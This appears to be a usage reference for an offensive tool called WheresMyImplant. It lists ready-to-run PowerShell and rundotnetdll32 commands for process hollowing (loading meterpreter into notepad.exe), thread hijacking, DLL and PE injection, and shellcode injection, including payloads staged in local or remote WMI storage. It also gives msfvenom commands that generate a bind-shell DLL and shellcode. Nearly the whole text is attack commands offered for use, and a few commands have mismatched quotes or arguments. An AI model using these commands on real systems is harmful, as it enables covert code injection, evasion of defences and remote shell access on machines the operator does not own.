## Process Hollowing
### Overview
This technique starts a suspended process, then overwrites the suspended process with a new PE
#### PowerShell<br>
`[WheresMyImplant.Injection]::HollowProcess("notepad.exe", "meterpreter.exe")`
#### rundotnetdll32 <br>
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,HollowProcess notepad.exe,meterpreter.exe`

## Thread Hijacking
#### PowerShell
`[WheresMyImplant.Injection]::HijackThread("495", $shellcode)`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,HijackThread 495,<shellcode>`

## Dll Injection
#### Payload Creation
`msfvenom -p windows/x64/shell_bind_tcp --format dll --arch x64 > /tmp/bind64.dll`<br>
#### PowerShell
`[WheresMyImplant.Injection]::LoadDll("495", "C:\evil.dll")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,LoadDll "495","C:\evil.dll"`

## PE Injection
#### PowerShell
`[WheresMyImplant.Injection]::InjectPE("495", "C:\evil.exe", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPE "495","C:\evil.dll"`

## PE Injection String
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEString("495", $base64PE, "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEString "495","<peString>,"arg1, arg2"`

## PE Injection from WMIFS
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEStringWMIFS("495", "WMIClassName", "FileName", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEStringWMIFS "495","WMIClassName","FileName","arg1, arg2"`

## PE Injection from Remote WMIFS
#### PowerShell
`[WheresMyImplant.Injection]::InjectPEStringWMIFSWMIFSRemote("495", "WMIClassName", "Username, "Password", "Filename", "arg1, arg2")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectPEStringWMIFS "495",<peString>,"arg1, arg2"`

## Shell Code Injection
#### Payload Creation
`msfvenom -p windows/x64/exec --format csharp CMD=calc.exe | base64`<br>
#### PowerShell
`[WheresMyImplant.Injection]:: InjectShellCode("", $shellcode)`
`[WheresMyImplant.Injection]:: InjectShellCode("495", $shellcode)`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCode "",<shellcode>`
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCode "495",<shellcode>`

## Shell Code Injection from WMIFS Storage
#### Payload Creation
`msfvenom -p windows/x64/exec --format csharp CMD=calc.exe | base64`<br>
#### PowerShell
`[WheresMyImplant.Injection]:: InjectShellCodeWMIFS("495", "WMIClassName", "ShellCodeName")`
#### rundotnetdll32
`rundotnetdll32.exe WheresMyImplant.dll,WheresMyImplant,Injection,InjectShellCodeWMIFS "495","WMIClassName", "ShellCodeName"`